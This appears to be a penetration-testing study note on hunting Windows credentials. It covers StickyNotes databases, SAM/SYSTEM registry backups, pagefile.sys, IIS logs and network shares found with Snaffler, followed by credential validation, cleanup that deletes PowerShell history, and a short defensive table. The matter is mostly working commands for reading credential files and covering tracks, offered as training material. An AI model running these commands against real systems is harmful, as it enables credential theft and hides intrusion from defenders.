# 03 — Advanced File System Hunting
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Basic credential searches yield no results; need to check unexpected locations (StickyNotes, backups, shares).
>
> **FLOW:** HUNT STICKYNOTES → CHECK SYSTEM/BACKUPS → ENUMERATE SHARES → RECURSIVE GREP
>
> **PRIMARY CHECKS:** `plum.sqlite`, `Snaffler`, `Select-String`, `strings`
>
> **GOAL:** Extract plaintext credentials hidden in SQLite databases, system backup files, and poorly secured network shares.

---

## 🎯 OBJECTIVE

Systematically search non-standard file locations for credentials. Users frequently store passwords in convenience applications like StickyNotes, forget them in system backup files, or leave them in plaintext within poorly secured network shares.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Snaffler (Automated network share hunting)
.\Snaffler.exe -s -o snaffler.log

# WinPEAS (Includes extensive file system searching)
.\winPEAS.exe quiet cmd searchfast
```

## Manual

### High-Value File Locations

```cmd
# StickyNotes Database
dir /s C:\Users\%USERNAME%\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes*\LocalState\plum.sqlite

# System Backups & Logs
dir %WINDIR%\repair\
dir %WINDIR%\System32\config\*.sav
dir %SYSTEMDRIVE%\pagefile.sys
```

> [!CHECK]  
> **Look for:**
> - `plum.sqlite` and its associated `-wal` (Write-Ahead Log) files.
> - Registry backups in `C:\Windows\repair\` or `C:\Windows\System32\config\`.
> - High-traffic network shares (e.g., `\\fileserver\IT$\`, `\\fileserver\backups\`).

---

# 🧭 02 — DECISION TREE

```text
                     NEED HIDDEN CREDS
                          │
                          ▼
                 Check StickyNotes?
                 (plum.sqlite)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Query SQLite    Check System Backups
              (PSSQLite)      (SAM/Repair/Logs)
                    │           │
                    ▼           ▼
              Found Creds?    Found Creds?
                    │           │
                   NO           NO
                    │           │
                    ▼           ▼
              Hunt Network    Recursive PowerShell
              Shares          Search (Select-String)
              (Snaffler)            │
                    │               ▼
                    ▼         Found Creds?
              Found Creds?          │
                    │              YES
                   YES              │
                    │               ▼
                    ▼         Validate & Use
              Validate & Use
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — StickyNotes Database (`plum.sqlite`)

> [!WHEN]  
> The target user utilizes the Windows StickyNotes application.

### CHECK
```powershell
# Locate the database and its Write-Ahead Log
Get-ChildItem -Path "C:\Users\*\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes*\LocalState\" -Recurse
```

### EXPLOIT (Method A: PSSQLite)
```powershell
# Import PSSQLite module
Import-Module .\PSSQLite.psd1

# Query the Notes table
$db = "C:\Users\htb-student\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite"
Invoke-SqliteQuery -Database $db -Query "SELECT Text FROM Note" | ft -wrap
```

### EXPLOIT (Method B: Strings on WAL file)
```bash
# If you can't run PowerShell modules, download the `-wal` file to your attack box
strings plum.sqlite-wal | grep -iE "password|pass|root|admin"
```

---

## Attack Vector 2 — System & Backup Files

> [!WHEN]  
> You have read access to system directories or backup locations.

### EXPLOIT
```cmd
# Check for readable registry backups (can be dumped with secretsdump.py)
type C:\Windows\repair\SAM
type C:\Windows\repair\SYSTEM

# Search IIS logs for GET requests containing passwords in URL parameters
findstr /SI "password=" C:\inetpub\logs\LogFiles\*.log

# Search pagefile.sys for memory-resident credentials (Requires SYSTEM/Admin)
strings C:\pagefile.sys | findstr /I "password"
```

> [!WARNING]  
> `pagefile.sys` is locked by the OS. You must copy it using a tool that bypasses file locks (e.g., `RawCopy.exe` or `Volume Shadow Copy`) before running `strings` on it.

---

## Attack Vector 3 — Network Share Hunting

> [!WHEN]  
> You are domain-joined and want to find credentials left in scripts, configs, or text files on file servers.

### EXPLOIT
```bash
# Run Snaffler to automatically crawl accessible shares for high-value files
.\Snaffler.exe -s -d inlanefreight.local -o snaffler_results.txt -v data

# Manually search specific IT shares
findstr /SIM /C:"password" \\fileserver\IT$\scripts\*.ps1
```

---

## Attack Vector 4 — Recursive PowerShell Searching

> [!WHEN]  
> You need to perform a highly targeted search across the local filesystem.

### EXPLOIT
```powershell
# Search all text/config files for specific keywords
Get-ChildItem -Path C:\ -Recurse -Include *.txt,*.xml,*.ini,*.config,*.ps1 -ErrorAction SilentlyContinue | 
Select-String -Pattern "password|credential|admin" -ErrorAction SilentlyContinue | 
Select-Object Path, LineNumber, Line
```

---

# 🧪 04 — VERIFICATION

After extraction:

```cmd
# Test extracted credentials immediately
runas /user:DOMAIN\bob_adm cmd.exe
net use \\target\share /user:DOMAIN\user password
```

> [!SUCCESS]  
> Authentication succeeds, confirming the extracted credential is valid and active.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Downloading large SQLite databases or `pagefile.sys` generates significant disk I/O and network traffic.

### Action
```cmd
# Delete downloaded databases and logs from the target
del C:\temp\plum.sqlite*
del C:\temp\snaffler_results.txt

# Clear PowerShell command history
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
ADVANCED FILE HUNTING
│
├── StickyNotes → Query plum.sqlite (PSSQLite / strings)
├── System Backups → Dump repair\SAM or IIS logs
├── Network Shares → Snaffler for automated crawling
└── Recursive Grep → Select-String for targeted keywords
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Find StickyNotes|`Get-ChildItem -Path C:\Users\*\AppData\...\plum.sqlite -Recurse`|
|Query SQLite (PS)|`Invoke-SqliteQuery -Database $db -Query "SELECT Text FROM Note"`|
|Strings on WAL|`strings plum.sqlite-wal \| grep -i password`|
|Check Backups|`dir C:\Windows\repair\`|
|Share Hunting|`.\Snaffler.exe -s -d inlanefreight.local -o results.txt`|
|Recursive Search|`Get-ChildItem -Recurse -Include *.txt \| Select-String "password"`|
|IIS Log Search|`findstr /SI "password=" C:\inetpub\logs\LogFiles\*.log`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|StickyNotes Dump|Access to `plum.sqlite` / `-wal` files|Educate users not to store creds in StickyNotes|
|Share Hunting|High volume of SMB read requests (Snaffler)|Restrict share permissions; Monitor file access|
|System Backups|Access to `C:\Windows\repair\`|Restrict read access to system directories|
|Pagefile Analysis|Use of `RawCopy` or VSS creation|Encrypt pagefile; Restrict VSS access|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Users are creative with their bad habits.** If they aren't saving passwords in Chrome, they are writing them on digital post-it notes (StickyNotes) or leaving them in a `backup.txt` on the `\\fileserver\IT` share. Always check the `-wal` file of SQLite databases, as it often contains the most recent (and unsaved) entries.

> [!TLDR]  
> **1. StickyNotes (plum.sqlite) → 2. System Backups → 3. Snaffler (Shares) → 4. Recursive Grep → 5. Validate.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

